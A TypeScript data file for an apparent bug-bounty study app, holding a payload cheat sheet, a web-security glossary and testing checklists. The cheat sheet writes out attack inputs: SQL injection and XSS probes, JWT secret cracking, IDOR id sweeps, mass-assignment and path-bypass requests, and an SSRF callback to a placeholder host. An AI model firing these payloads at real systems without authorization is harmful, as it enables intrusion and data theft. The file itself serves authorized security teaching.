// Static reference content for the Arsenal, Checklists and Glossary. Educational, for authorized testing.

export interface Payload { cat: string; title: string; snippet: string; note: string }
export const PAYLOADS: Payload[] = [
  { cat: "Recon", title: "Subdomains (passive)", snippet: "subfinder -d target.com -all -silent | httpx -silent -title -tech-detect", note: "Enumerate then probe what's alive." },
  { cat: "Recon", title: "Certificate transparency", snippet: "curl -s 'https://crt.sh/?q=%25.target.com&output=json' | jq -r '.[].name_value' | sort -u", note: "Subdomains from issued certs." },
  { cat: "Recon", title: "Historic URLs", snippet: "gau target.com | sort -u | grep '=' | tee params.txt", note: "Old endpoints & parameters from archives." },
  { cat: "Content discovery", title: "Directory fuzz", snippet: "ffuf -u https://app.target.com/FUZZ -w raft-medium-words.txt -mc 200,204,301,302,401,403 -ac", note: "-ac auto-calibrates noise." },
  { cat: "Content discovery", title: "Endpoints in JS", snippet: "grep -Eo '\"/api/[a-zA-Z0-9_/.-]+' main.*.js | sort -u", note: "JS bundles leak hidden routes." },
  { cat: "IDOR", title: "Numeric sweep (respect scope!)", snippet: "ffuf -u https://api.target.com/invoices/FUZZ -w <(seq 1000 1100) -H 'Authorization: Bearer $T' -mc 200", note: "Only on your own objects / with permission." },
  { cat: "IDOR", title: "Parameter pollution", snippet: '{"id": "MINE", "id": "VICTIM"}   # or  ?id=MINE&id=VICTIM  # or  {"id":["VICTIM"]}', note: "Parsers may pick a different value than the auth check." },
  { cat: "Access control", title: "Mass assignment", snippet: 'PATCH /api/me\n{"name":"x","role":"admin","isVerified":true}', note: "Send fields the UI never sends." },
  { cat: "Access control", title: "Path bypasses", snippet: "/admin  ->  /ADMIN  /admin/  /admin;.css  /%2e/admin  /api/v1/admin", note: "Case, trailing slash, old versions." },
  { cat: "JWT", title: "Decode payload", snippet: "echo $JWT | cut -d. -f2 | base64 -d 2>/dev/null; echo", note: "Payload is readable — inspect role/exp." },
  { cat: "JWT", title: "None / weak-secret checks", snippet: "# try alg:none, and crack HS256:\nhashcat -m 16500 jwt.txt wordlist.txt", note: "Weak secret → forge any claim." },
  { cat: "SQLi", title: "Boolean / time", snippet: "' AND 1=1-- -   vs   ' AND 1=2-- -\n' AND SLEEP(5)-- -   (MySQL)", note: "Detect before exploiting; stop at minimal proof." },
  { cat: "SQLi", title: "sqlmap on a saved request", snippet: "sqlmap -r req.txt -p id --batch --level 2", note: "Save the request from the proxy first." },
  { cat: "XSS", title: "Context probes", snippet: '<img src=x onerror=alert(document.domain)>\n" autofocus onfocus=alert(1) x="\n\';alert(1);//', note: "HTML / attribute / JS-string contexts." },
  { cat: "SSRF", title: "Minimal proof (OOB)", snippet: "https://YOUR-collab-id.oastify.com/   # watch for a callback", note: "Prove the server reaches out; don't pivot further." },
];

export interface Term { term: string; def: string; tags: string[] }
export const GLOSSARY: Term[] = [
  { term: "IDOR / BOLA", def: "Insecure Direct Object Reference: the server uses an id from the request without checking you may access that object. BOLA is its API name (OWASP API #1).", tags: ["access"] },
  { term: "BFLA", def: "Broken Function Level Authorization: a lower-privileged user can invoke a higher-privileged function/endpoint.", tags: ["access"] },
  { term: "Mass assignment", def: "The app binds client-supplied fields straight onto an object, letting you set fields the UI never exposes (e.g. role).", tags: ["access"] },
  { term: "CSRF", def: "Cross-Site Request Forgery: a victim's browser is tricked into sending an authenticated state-changing request. SameSite cookies and tokens defend it.", tags: ["web"] },
  { term: "SSRF", def: "Server-Side Request Forgery: you make the server fetch a URL you choose, typically an internal resource it shouldn't reach.", tags: ["web"] },
  { term: "Reflected / Stored / DOM XSS", def: "Attacker JS running in a victim's session: reflected (echoed back), stored (saved and served to others), or DOM-based (client sink from a source).", tags: ["web"] },
  { term: "Same-Origin Policy (SOP)", def: "Browsers block a page from reading responses of another origin (scheme+host+port). It does not block sending — hence CSRF.", tags: ["web"] },
  { term: "CORS", def: "A controlled relaxation of SOP via Access-Control-* headers. Reflecting any Origin with credentials is the dangerous misconfig.", tags: ["web"] },
  { term: "JWT", def: "JSON Web Token: header.payload.signature (base64url). The payload is readable, not encrypted; the signature protects integrity.", tags: ["auth"] },
  { term: "Flash loan", def: "Borrow large capital with no collateral inside one transaction — the DeFi equaliser that turns accounting/oracle bugs into real drains.", tags: ["web3"] },
  { term: "Reentrancy", def: "A contract makes an external call before updating its state, letting the callee re-enter and act on stale state. Checks-effects-interactions defends it.", tags: ["web3"] },
  { term: "VDP vs BBP", def: "Vulnerability Disclosure Program (reputation, no pay) vs Bug Bounty Program (pays by severity).", tags: ["process"] },
  { term: "Signal (HackerOne)", def: "A reputation metric from the quality of your reports; some programs require a minimum Signal to participate.", tags: ["process"] },
];

export interface Checklist { id: string; title: string; items: string[] }
export const CHECKLISTS: Checklist[] = [
  { id: "web-recon", title: "Web recon", items: [
    "Enumerate subdomains (passive + active) and probe live hosts",
    "Pull historic URLs (gau/wayback) and extract parameters",
    "Fuzz content: .git, .env, swagger/openapi, /actuator, backups, robots/sitemap",
    "Collect & grep JS bundles for endpoints, roles, keys, feature flags",
    "Check source maps (.map) for original source",
    "Map tech stack and note different stacks (acquisitions)",
  ] },
  { id: "access", title: "Access control", items: [
    "Create two accounts (A victim, B attacker) in separate profiles",
    "Replay A's requests with B's session; test every HTTP verb",
    "Swap object ids (path, query, body, headers, GraphQL vars)",
    "Try mass assignment (role, isVerified, plan)",
    "Build an endpoint × role matrix (admin/member/other-org/anon)",
    "Check stale access after removal from an org/team",
  ] },
  { id: "auth", title: "Auth & session", items: [
    "Password reset: token in Referer, predictable/non-expiring, host-header poisoning, reuse",
    "Rate limit on login and on 2FA code entry",
    "OAuth: redirect_uri tampering, missing state, account linking by email",
    "JWT: decode claims, try alg:none, weak secret, unverified role",
    "Logout invalidates server-side; tokens rotate after password change",
  ] },
  { id: "report", title: "Before you submit", items: [
    "Confirmed impact with minimal access (two of your own accounts)",
    "Clear title: [Severity] vuln in feature → impact",
    "Numbered repro steps with exact requests",
    "Impact tied to the business; severity calibrated (CVSS)",
    "Remediation recommended; PoC attached (short)",
    "Checked it's in scope and not an excluded class",
  ] },
];
